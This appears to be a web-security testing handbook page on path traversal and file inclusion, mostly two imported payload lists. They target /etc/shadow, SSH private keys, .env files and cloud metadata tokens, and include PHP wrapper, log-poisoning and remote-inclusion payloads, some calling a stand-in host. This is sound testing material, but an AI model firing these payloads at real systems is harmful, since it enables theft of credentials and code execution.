<!-- status: done -->
## WEB-HUNT-20 · Path Traversal {#web-hunt-20}

> **Source — OWASP-Hunting v1.0.2** · repo category `Path-Traversal` · group *Access control*. Imported verbatim: description, attack vectors, testing approach and **all payload files** (payloads unmodified). [OWASP-Hunting]
>
> **SRB topic:** [WEB-SRV-01 · Path Traversal](#web-srv-01)

### In plain English [SRB]
`../` sequences escape the intended directory so you can read (or write) files outside the web root, like config files or credentials.

### Description
Path traversal (also known as directory traversal) is a web security vulnerability that allows an attacker to read arbitrary files on the server that is running an application. This might include application code and data, credentials for back-end systems, and sensitive operating system files.

### Common Attack Vectors
- File download functionality
- File upload functionality
- Template inclusion
- Image/document display features
- Static resource serving

### Testing Approach
Submit path traversal sequences (../, ..\.., etc.) in file parameters to attempt to access files outside the intended directory.

### Payload files — imported verbatim [OWASP-Hunting]

<details class="payloads"><summary><code>lfi-wrapper-payloads.txt</code> — 179 lines [OWASP-Hunting]</summary>

~~~~text
# Local and Remote File Inclusion: PHP Wrappers, Filters and Log/Session Vectors
# Use against include/require/file_get_contents sinks in an application you own. Read harmless files and stop at proof.

# php://filter: read source without executing it
php://filter/convert.base64-encode/resource=index.php
php://filter/read=convert.base64-encode/resource=index.php
php://filter/convert.base64-encode/resource=../config.php
php://filter/convert.base64-encode/resource=/etc/hostname
php://filter/read=string.rot13/resource=index.php
php://filter/convert.iconv.utf-8.utf-16/resource=index.php
php://filter/convert.iconv.utf-8.utf-16le/resource=index.php
php://filter/zlib.deflate/convert.base64-encode/resource=index.php
php://filter/read=convert.base64-encode|convert.base64-encode/resource=index.php
php://filter/string.strip_tags/resource=index.php
php://filter/convert.quoted-printable-encode/resource=index.php
php://filter/read=string.toupper/resource=/etc/hostname
php://filter/resource=index.php
php://filter/convert.base64-decode/resource=index.php

# php://filter chain generation (iconv-based chains that construct arbitrary content; tool-generated)
python3 php_filter_chain_generator.py --chain '<?= "filter-chain-marker"; ?>'
php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.base64-decode/resource=php://temp
# The generated chain is long; submit it as the include parameter value and look for the marker in the response

# php://input and data:// (require allow_url_include=On)
php://input
data://text/plain,<?php echo 'lfi-data-marker'; ?>
data://text/plain;base64,PD9waHAgZWNobyAnbGZpLWRhdGEtbWFya2VyJzsgPz4=
data:text/plain,<?php echo 'lfi-data-marker'; ?>
data:text/plain;base64,PD9waHAgZWNobyAnbGZpLWRhdGEtbWFya2VyJzsgPz4=

# expect:// (requires the expect extension)
expect://id
expect://hostname

# zip:// and phar:// (include a file inside an uploaded archive)
zip://uploads/archive.zip%23marker.php
zip://uploads/avatar.jpg%23marker
phar://uploads/archive.phar/marker.php
phar://uploads/avatar.jpg/marker.php
compress.zlib://uploads/archive.gz
compress.bzip2://uploads/archive.bz2
glob:///etc/host*
glob://*.php

# file:// and other schemes
file://localhost/etc/hostname
file:///C:/Windows/win.ini
file:///proc/self/environ
file:///proc/self/cmdline
file:///var/www/html/index.php
ogg://x
ssh2.exec://user@localhost/id
rar://uploads/archive.rar%23marker.php
php://fd/0
php://memory
php://temp
php://stdin
php://output

# Remote file inclusion (allow_url_include=On): the file must be hosted on a system you control
http://oast.example.test/rfi-marker.txt
http://oast.example.test/rfi-marker.txt?
http://oast.example.test/rfi-marker.txt%00
https://oast.example.test/rfi-marker.txt
//oast.example.test/rfi-marker.txt
\\oast.example.test\share\rfi-marker.txt
ftp://oast.example.test/rfi-marker.txt
http:\\oast.example.test\rfi-marker.txt
HtTp://oast.example.test/rfi-marker.txt

# Extension-appending bypass (the application adds .php or another suffix)
../../../../etc/hostname%00
../../../../etc/hostname%00.php
../../../../etc/hostname?
../../../../etc/hostname#
../../../../etc/hostname/.
../../../../etc/hostname/./././././././././././././././
../../../../etc/hostname/../hostname
php://filter/convert.base64-encode/resource=index
php://filter/convert.base64-encode/resource=config

# Log file poisoning (write a PHP marker into a log through a request header, then include the log)
User-Agent: <?php echo 'lfi-log-marker'; ?>
Referer: <?php echo 'lfi-log-marker'; ?>
GET /<?php echo 'lfi-log-marker'; ?> HTTP/1.1
../../../../var/log/apache2/access.log
../../../../var/log/apache2/error.log
../../../../var/log/nginx/access.log
../../../../var/log/nginx/error.log
../../../../var/log/httpd/access_log
../../../../var/log/httpd/error_log
../../../../var/log/auth.log
../../../../var/log/mail.log
../../../../var/log/vsftpd.log
../../../../var/log/sshd.log
../../../../var/log/syslog
../../../../var/log/messages
../../../../var/log/php_errors.log
../../../../opt/lampp/logs/access_log
../../../../usr/local/apache2/logs/access_log
../../../../xampp/apache/logs/access.log
../../../../Windows/System32/LogFiles/HTTPERR/httperr1.log

# Session file inclusion (set a session value that contains a PHP marker, then include the session file)
../../../../var/lib/php/sessions/sess_<PHPSESSID>
../../../../var/lib/php5/sess_<PHPSESSID>
../../../../var/lib/php/session/sess_<PHPSESSID>
../../../../tmp/sess_<PHPSESSID>
../../../../Windows/Temp/sess_<PHPSESSID>
../../../../var/tmp/sess_<PHPSESSID>

# /proc based vectors (Linux)
../../../../proc/self/environ
../../../../proc/self/cmdline
../../../../proc/self/status
../../../../proc/self/cwd/index.php
../../../../proc/self/exe
../../../../proc/self/fd/0
../../../../proc/self/fd/1
../../../../proc/self/fd/2
../../../../proc/self/fd/3
../../../../proc/self/fd/4
../../../../proc/self/fd/5
../../../../proc/self/maps
../../../../proc/self/mounts
../../../../proc/self/net/tcp
../../../../proc/self/net/arp
../../../../proc/net/fib_trie
../../../../proc/version
../../../../proc/cpuinfo
../../../../proc/sched_debug
../../../../proc/net/route
../../../../proc/mounts
../../../../proc/1/cmdline
../../../../proc/self/root/etc/hostname
../../../../proc/self/root/proc/self/environ

# Upload-then-include and temp file paths
../../../../tmp/php<random>
../../../../var/lib/php/uploads/php<random>
../../../../Windows/Temp/php<random>.tmp
../../../../tmp/phpinfo-lfi-marker

# PEAR / pearcmd via include (register_argc_argv=On, pear installed): writes a marker file
?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=echo('lfi-pear-marker')?>+/tmp/lfi-pear.php
?file=/usr/local/lib/php/pearcmd.php&+install+-R+/tmp+http://oast.example.test/pear-marker.tgz
../../../../usr/local/lib/php/pearcmd.php
../../../../usr/share/php/pearcmd.php
../../../../usr/share/php/PEAR.php

# Other language include sinks
# Java JSP: <jsp:include page="${param.p}"/> with ?p=../../WEB-INF/web.xml
../../WEB-INF/web.xml
../../WEB-INF/classes/application.properties
../../META-INF/MANIFEST.MF
# Node/Express res.sendFile / require(userInput)
../../package.json
../../.env
# ASP.NET: Server.Execute / Include file virtual
../../web.config
../../App_Data/
../../bin/
# Python: open(user_input), send_file, template include
../../app.py
../../settings.py
../../requirements.txt
# Ruby/Rails: render file:, send_file
../../config/database.yml
../../config/secrets.yml
../../Gemfile

# Detection strings in output after a successful read
root:x:0:0:
[extensions]
[fonts]
for 16-bit app support
DB_PASSWORD
spring.datasource
~~~~

</details>

<details class="payloads"><summary><code>path-traversal-payloads.txt</code> — 343 lines [OWASP-Hunting]</summary>

~~~~text
# Path Traversal Payloads

# Basic traversal
../
../../
../../../
../../../../
../../../../../
../../../../../../
../../../../../../../

# URL encoded
..%2F
..%2F..%2F
..%2F..%2F..%2F
..%252f
..%252f..%252f

# Double URL encoded
..%252F
..%252F..%252F

# Windows paths
..\
..\..\
..\..\..\
..%5C
..%5C..%5C
..%255C

# Null byte injection
../../../etc/passwd%00
../../../etc/passwd%00.jpg
..%2F..%2F..%2Fetc%2Fpasswd%00

# Common target files
../../../etc/passwd
../../../etc/shadow
../../../etc/hosts
../../../windows/system32/config/sam
../../../windows/win.ini
../../../boot.ini
..\..\..\..\windows\system.ini

# Web server files
../../../var/www/html/index.php
../../../usr/local/apache/conf/httpd.conf
../../../etc/httpd/conf/httpd.conf
../../../etc/nginx/nginx.conf

# Application files
../../../config/database.yml
../../../.env
../../../web.config
../../../application.properties

# Advanced encoding techniques
..%c1%9c
..%f0%80%80%af
..%c0%2f
..%c0%5c

# Unicode bypass
..%u2216
..%u2215
..%uEFC8
..%uF025

# 16-bit Unicode
%c0%ae%c0%ae/
%c0%ae%c0%ae%c0%af

# UTF-8 encoding
%e0%80%ae%e0%80%ae/
%c0%2e%c0%2e/
%uff0e%uff0e/

# Overlong UTF-8
..%c0%af
..%e0%80%af
..%c0%2e%c0%2e%c0%2f

# Backslash variations
..\..
..\\
..\\..\\
%2e%2e%5c
%2e%2e%2f

# Mixed slash/backslash
..\/
..\/..\
../\..\
..\/../

# Absolute path bypass
/etc/passwd
/etc/shadow
/etc/hosts
/var/log/apache2/access.log
/var/log/auth.log
/proc/self/environ
/proc/self/cmdline
/proc/self/fd/0
/proc/self/fd/1
/proc/self/fd/2

# Windows absolute paths
C:\Windows\System32\drivers\etc\hosts
C:\Windows\System32\config\SAM
C:\Windows\System32\config\SYSTEM
C:\boot.ini
C:\inetpub\wwwroot\web.config

# Nested traversal
....//
....\/
..../\
....\\

# Dot segment bypass
./../
./../../
././../
./.././../

# Multiple slashes
...//
....///
.....////

# Filter bypass with current directory
.//.//.//.//..//
.//.//.//.//.//

# Stripped traversal (if ../ is filtered)
...//...//
....\/....\/
..;/..;/
..;//..;//

# Null byte variations
../../../etc/passwd%00.png
../../../etc/passwd\x00
../../../etc/passwd\0

# Path normalization bypass
/var/www/../../etc/passwd
/./var/./www/./../../etc/passwd
//var//www//../../etc/passwd

# URL parameter pollution
?file=safe.txt&file=../../../etc/passwd
?path=images&path=../../../etc/passwd

# Common web files
../../../index.php
../../../index.html
../../../wp-config.php
../../../configuration.php
../../../settings.php
../../../config.php
../.git/config
../.env
../.htaccess

# Framework-specific files
# Laravel
# Same path, repeated for this stack.
../../../.env
../../../storage/logs/laravel.log
../../../config/database.php
../../../config/app.php

# Symfony
../../../.env.local
../../../config/packages/security.yaml
../../../var/log/dev.log

# Django
../../../settings.py
../../../manage.py
../../../db.sqlite3

# Spring Boot
# Same path, repeated for this stack.
../../../application.properties
../../../application.yml
../../../application-prod.properties

# Ruby on Rails
# Same path, repeated for this stack.
../../../config/database.yml
../../../config/secrets.yml
../../../Gemfile

# Node.js/Express
../../../package.json
# Same path, repeated for this stack.
../../../.env
../../../config/default.json

# ASP.NET
# Same path, repeated for this stack.
../../../web.config
../../../Web.config
../../../appsettings.json
../../../appsettings.Production.json

# Java
../../../WEB-INF/web.xml
../../../META-INF/context.xml
../../../WEB-INF/classes/application.properties

# Cloud provider metadata
../../../../../../proc/self/environ
../../../../../../proc/version
../../../../../../proc/cmdline

# AWS metadata
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/user-data/
http://169.254.169.254/latest/dynamic/instance-identity/document

# Azure metadata
http://169.254.169.254/metadata/instance?api-version=2021-02-01

# GCP metadata
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Docker
../../../../../../proc/self/cgroup
../../../../../../proc/self/mountinfo
../../../../../../etc/hostname

# Log files
../../../var/log/apache2/access.log
../../../var/log/apache2/error.log
../../../var/log/nginx/access.log
../../../var/log/nginx/error.log
../../../var/log/auth.log
../../../var/log/syslog
../../../var/log/mail.log
../../../var/log/mysql/error.log

# Windows log files
C:\Windows\System32\winevt\Logs\Application.evtx
C:\Windows\System32\winevt\Logs\Security.evtx
C:\Windows\System32\winevt\Logs\System.evtx

# SSH keys
../../../root/.ssh/id_rsa
../../../root/.ssh/id_dsa
../../../root/.ssh/authorized_keys
../../../home/user/.ssh/id_rsa
../../../home/user/.ssh/authorized_keys

# Database files
../../../var/lib/mysql/mysql/user.MYD
../../../var/lib/postgresql/data/pg_hba.conf
../../../var/lib/mongodb/data/db

# Backup files
../../../backup.sql
../../../database.sql
../../../db_backup.sql
../../../site_backup.tar.gz
../../../backup.zip

# Source code files
../../../.git/HEAD
../../../.git/config
../../../.git/logs/HEAD
../../../.svn/entries
../../../.hg/hgrc

# Session files
../../../tmp/sess_*
../../../var/lib/php/sessions/sess_*
../../../tmp/sessions/*

# Cache files
../../../tmp/cache/*
../../../var/cache/*
../../../storage/cache/*

# Temporary files
../../../tmp/*
../../../temp/*
../../../var/tmp/*

# SSRF via path traversal
file:///etc/passwd
file:///C:/Windows/System32/drivers/etc/hosts
file://localhost/etc/passwd
file://127.0.0.1/etc/passwd

# Path traversal in cookies
Cookie: file=../../../etc/passwd
Cookie: path=../../../var/www/html/index.php

# Path traversal in headers
X-File: ../../../etc/passwd
X-Path: ../../../var/www/html/config.php
User-Agent: ../../../etc/passwd
Referer: ../../../etc/passwd

# Path traversal in JSON
{"file":"../../../etc/passwd"}
{"path":"../../../var/www/html/config.php"}
{"template":"../../../etc/passwd"}

# Path traversal in XML
<file>../../../etc/passwd</file>
<path>../../../var/www/html/config.php</path>

# Polyglot path traversal
....//....//....//etc/passwd
..%252f..%252f..%252fetc/passwd
..%c0%af..%c0%af..%c0%afetc/passwd

# Filter evasion
..%00/..%00/..%00/etc/passwd
..%20/..%20/..%20/etc/passwd
..%09/..%09/..%09/etc/passwd

# Case sensitivity (Windows)
..\\..\\..\\..\\..\\..\\..\\.\\ETC\\PASSWD
..\\..\\..\\..\\..\\..\\..\\.\\Etc\\Passwd

# Alternate data streams (Windows)
../../../test.txt::$DATA
../../../test.txt::$INDEX_ALLOCATION

# UNC paths (Windows)
\\\\localhost\\C$\\Windows\\System32\\drivers\\etc\\hosts
\\\\127.0.0.1\\C$\\Windows\\System32\\config\\SAM

# Mac/Linux specific
../../../etc/master.passwd
../../../private/etc/master.passwd
../../../Library/Preferences/SystemConfiguration/com.apple.airport.preferences.plist
~~~~

</details>

### Sources
OWASP-Hunting v1.0.2 — repo category `Path-Traversal` (README + lfi-wrapper-payloads.txt, path-traversal-payloads.txt), MIT-licensed. Cross-ref: WEB-SRV-01 · Path Traversal.
